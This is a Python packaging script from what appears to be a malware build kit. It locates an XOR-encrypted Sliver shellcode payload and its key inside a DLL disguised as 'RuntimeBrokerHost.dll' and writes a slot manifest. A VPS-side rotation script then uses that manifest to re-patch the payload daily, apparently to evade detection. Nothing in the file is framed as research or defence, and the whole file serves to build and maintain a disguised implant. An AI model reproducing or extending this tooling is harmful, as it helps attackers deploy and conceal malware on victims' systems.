#!/usr/bin/env python3
"""
gen_slots.py — packaging-time slot manifest for the VPS daily rotation.

Parses src/common/encoded_strings.cpp for every encoded blob, records the exact
encoded bytes, and locates the payload XOR key + sliver blob offsets inside the
just-linked DLL. The blob source of truth is src/payload/generated/shellcode_blob.obj
(the encrypted payload as the linker sees it); the beacon plaintext is recovered
with build/payload.key. The result (out/slots.json) is what daily_rotate.py on
the VPS uses to find and patch every slot by content — no hardcoded offsets.

Run after every build, BEFORE packaging the vps-kit:
    python tools/gen_slots.py
"""

import json
import os
import re
import struct
import sys

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))


def coff_rdata(path):
    """Extract section data from a plain COFF object (make_blob_obj.py output)."""
    d = open(path, "rb").read()
    nsec = struct.unpack_from("<H", d, 2)[0]
    out = {}
    for i in range(nsec):
        off = 20 + i * 40
        name = d[off:off + 8].rstrip(b"\0").decode(errors="replace")
        size = struct.unpack_from("<I", d, off + 16)[0]
        ptr = struct.unpack_from("<I", d, off + 20)[0]
        out[name] = d[ptr:ptr + size]
    return out


def main():
    src = open(os.path.join(ROOT, "src", "common", "encoded_strings.cpp"),
               encoding="utf-8", errors="replace").read()

    slots = {}
    for m in re.finditer(r"const BYTE (k\w+)\[\] = \{(.*?)\};", src, re.S):
        name, body = m.group(1), m.group(2)
        data = bytes(int(h, 16) for h in re.findall(r"0x([0-9A-Fa-f]{2})", body))
        if data:
            slots[name] = data.hex()
    print(f"[+] {len(slots)} encoded blobs")

    key = bytes.fromhex(open(os.path.join(ROOT, "build", "payload.key")).read().strip())
    slots["payload_xor_key"] = key.hex()

    blob = coff_rdata(os.path.join(ROOT, "src", "payload", "generated", "shellcode_blob.obj"))["rdata"]
    print(f"[+] payload blob from obj: {len(blob)} bytes")

    dll = open(os.path.join(ROOT, "out", "RuntimeBrokerHost.dll"), "rb").read()
    needle = blob[:256]
    off = dll.find(needle)
    if off < 0:
        print("[!] payload blob not found in DLL — is the build current?", file=sys.stderr)
        sys.exit(1)
    if dll.find(needle, off + 1) >= 0:
        print("[!] payload blob matches multiple offsets", file=sys.stderr)
        sys.exit(1)
    slots["payload_blob_offset"] = f"0x{off:X}"
    slots["payload_blob_size"] = f"0x{len(blob):X}"
    print(f"[+] payload blob @ 0x{off:X} in DLL")

    # Sanity: the encrypted blob must XOR back to sliver shellcode (PE-ish start
    # is not guaranteed for raw sc; check it is not all-zero instead).
    plain_head = bytes(b ^ key[i % len(key)] for i, b in enumerate(blob[:64]))
    if not any(plain_head):
        print("[!] blob decodes to zeros — key mismatch?", file=sys.stderr)
        sys.exit(1)

    out = os.path.join(ROOT, "out", "slots.json")
    with open(out, "w") as f:
        json.dump(slots, f, indent=1)
    print(f"[+] {out}")


if __name__ == "__main__":
    main()
